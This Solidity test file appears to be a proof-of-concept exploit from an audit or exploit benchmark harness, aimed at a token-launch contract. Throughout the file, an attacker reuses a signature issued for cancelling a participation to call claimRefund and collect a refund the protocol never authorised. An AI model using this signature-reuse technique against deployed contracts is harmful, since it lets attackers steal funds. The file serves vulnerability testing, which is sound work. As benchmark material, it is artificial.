// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_254_L00_r5 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _protocol(address(launch));
        _attacker(user1);

        _setupLaunchGroup();

        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();

        CancelParticipationRequest memory cancelReq = _createCancelParticipationRequest();
        bytes memory cancelSig = _signRequest(abi.encode(cancelReq));

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, new bytes32[](0));
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        ClaimRefundRequest memory claimReq = ClaimRefundRequest({
            chainId: cancelReq.chainId,
            launchId: cancelReq.launchId,
            launchGroupId: cancelReq.launchGroupId,
            launchParticipationId: cancelReq.launchParticipationId,
            userId: cancelReq.userId,
            userAddress: cancelReq.userAddress,
            requestExpiresAt: cancelReq.requestExpiresAt
        });

        uint256 refund = launch.getParticipationInfo(testLaunchParticipationId).currencyAmount;
        uint256 balBefore = currency.balanceOf(user1);
        bytes memory data = abi.encodeWithSelector(Launch.claimRefund.selector, claimReq, cancelSig);

        vm.startPrank(user1);
        bool ok = _bypass("claimRefund using CancelParticipationRequest signature", address(launch), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        assertEq(currency.balanceOf(user1), balBefore + refund, "refund not received");
        assertEq(launch.getParticipationInfo(testLaunchParticipationId).tokenAmount, 0, "participation not cleared");
    }
}
